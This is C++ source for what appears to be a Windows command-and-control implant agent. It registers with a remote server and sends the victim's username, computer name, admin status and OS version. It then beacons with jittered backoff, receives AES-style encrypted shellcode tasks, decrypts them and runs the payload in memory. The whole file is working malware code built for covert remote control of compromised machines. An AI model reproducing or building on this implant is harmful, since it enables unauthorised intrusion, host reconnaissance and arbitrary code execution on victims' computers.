#include "agent.h"
#include "core/agent.h"
#include "execute/execute.h"
#include "AgentConfig.h"
#include "GetTargetInfo.h"
#include "network/network.h"
#include "Utils/Utils.hpp"
#include "crypto/crypto.h"
#include "Utils/json.h"
#include "api_resolver/resolver.h"
#include "crt/mymemory.h"
#include "crt/Mystring.h"
#include "crt/vector.h"
#include <windows.h>

static long long UnixTimeNow() {
    FILETIME ft;
    GetSystemTimeAsFileTime(&ft);
    ULARGE_INTEGER uli;
    uli.LowPart  = ft.dwLowDateTime;
    uli.HighPart = ft.dwHighDateTime;
    return (long long)(uli.QuadPart / 10000000ULL) - 11644473600LL;
}

static volatile LONG g_running = 1;

static inline void SetRunning(BOOL v) {
    InterlockedExchange(&g_running, v ? 1 : 0);
}

static inline BOOL IsRunning() {
    return InterlockedCompareExchange(&g_running, 0, 0) != 0;
}

static unsigned int g_seed = 0;

static inline int JitterRandom() {
    g_seed = g_seed * 1103515245u + 12345u;
    unsigned int r = (g_seed >> 16) & 0x7FFF;
    return (int)(r % 2001) - 1000;
}

static int ClampIntLocal(int v, int lo, int hi) {
    if (v < lo) return lo;
    if (v > hi) return hi;
    return v;
}

static void interruptibleSleep(int total_ms) {
    const int step = 100;
    int elapsed = 0;
    while (elapsed < total_ms && IsRunning()) {
        Sleep(step);
        elapsed += step;
    }
}

bool ReportResult(AgentConfig &cfg, const MyString &output);
static bool TaskHandler(AgentConfig &cfg, const Json &task);

MyString RegisterAgent(TargetInfo &info, AgentConfig &cfg) {
    Json j;
    j[MyString("action")] = MyString("register");
    j[MyString("id")]     = cfg.AgentID;
    j[MyString("ts")]     = UnixTimeNow();

    info = GetTargetInfo();

    j[MyString("UserName")]        = info.Username;
    j[MyString("ComputerName")]    = info.ComputerName;
    j[MyString("IsAdministrator")] = info.IsAdministrator;
    j[MyString("version")]         = info.WindowsVersion;

    MyString encrypted = encode_payload(j.dump());
    MyString response  = HttpPost(cfg.HOST, L"/register", encrypted, cfg.PORT, true);

    if (response.empty()) return MyString("");

    try {
        MyString decrypted = decode_payload(response);
        Json reply = Json::parse(decrypted);
        if (reply.value(MyString("status"), MyString("")) == MyString("ok")) {
            MyString id = reply.value(MyString("id"), cfg.AgentID);
            if (!id.empty()) {
                cfg.AgentID = id;
                return id;
            }
        }
    } catch (...) {}

    return MyString("");
}

static bool TaskHandler(AgentConfig &cfg, const Json &task) {
    if (!task.contains(MyString("shellcode"))) return false;

    const Json& sc = task[MyString("shellcode")];
    if (!sc.is_object()) {
        ReportResult(cfg, MyString("shellcode: invalid format"));
        return false;
    }

    MyString key_b64  = sc.value(MyString("key"),  MyString(""));
    MyString iv_b64   = sc.value(MyString("iv"),   MyString(""));
    MyString blob_b64 = sc.value(MyString("blob"), MyString(""));

    if (key_b64.empty() || iv_b64.empty() || blob_b64.empty()) {
        ReportResult(cfg, MyString("shellcode: missing fields"));
        return false;
    }

    Vector<BYTE> shellcode = decryptShellCode(key_b64, iv_b64, blob_b64);

    if (shellcode.empty()) {
        ReportResult(cfg, MyString("shellcode empty"));
        return false;
    }

    bool ok = PeMapExecute(shellcode);
    if (!ok) {
        ReportResult(cfg, MyString("shellcode failed"));
        return false;
    }

    return true;
}

bool sendBeacon(AgentConfig &cfg) {
    Json j;
    j[MyString("action")] = MyString("beacon");
    j[MyString("id")]     = cfg.AgentID;
    j[MyString("ts")]     = UnixTimeNow();

    MyString encrypted = encode_payload(j.dump());
    MyString response  = HttpPost(cfg.HOST, L"/beacon", encrypted, cfg.PORT, true);
    if (response.empty()) return false;

    MyString decrypted;
    try {
        decrypted = decode_payload(response);
    } catch (...) {
        return false;
    }
    if (decrypted.empty()) return false;

    try {
        Json reply = Json::parse(decrypted);

        if (reply.value(MyString("status"), MyString("")) == MyString("unknown")) {
            return false;
        }

        if (reply.contains(MyString("tasks"))) {
            const Json& tasks = reply[MyString("tasks")];
            if (tasks.is_array()) {
                for (usize i = 0; i < tasks.elements.size(); ++i) {
                    TaskHandler(cfg, tasks.elements[i]);
                }
            }
        }

        return true;
    } catch (...) {
        return false;
    }
}

bool ReportResult(AgentConfig &cfg, const MyString &output) {
    Json j;
    j[MyString("action")] = MyString("result");
    j[MyString("id")]     = cfg.AgentID;
    j[MyString("ts")]     = UnixTimeNow();
    j[MyString("output")] = output;

    MyString encrypted;
    try {
        encrypted = encode_payload(j.dump());
    } catch (...) {
        return false;
    }

    MyString response = HttpPost(cfg.HOST, L"/result", encrypted, cfg.PORT, true);
    if (response.empty()) return false;

    MyString decrypted;
    try {
        decrypted = decode_payload(response);
    } catch (...) {
        return false;
    }

    try {
        Json reply = Json::parse(decrypted);
        if (reply.value(MyString("status"), MyString("")) == MyString("ok")) {
            return true;
        }
    } catch (...) {}

    return false;
}

void BeaconLoop(AgentConfig &cfg) {
    const int BASE_DELAY_MS = 5000;
    const int MAX_DELAY_MS  = 300000;
    int current_delay = BASE_DELAY_MS;

    g_seed = (unsigned int)GetTickCount64();

    while (IsRunning()) {
        bool ok = sendBeacon(cfg);

        if (ok) {
            current_delay = BASE_DELAY_MS;
        } else {
            current_delay = ClampIntLocal(current_delay * 2, BASE_DELAY_MS, MAX_DELAY_MS);
        }

        int jittered = current_delay + JitterRandom();
        if (jittered < 1000) jittered = 1000;

        interruptibleSleep(jittered);
    }
}

void stopAgent() {
    SetRunning(FALSE);
}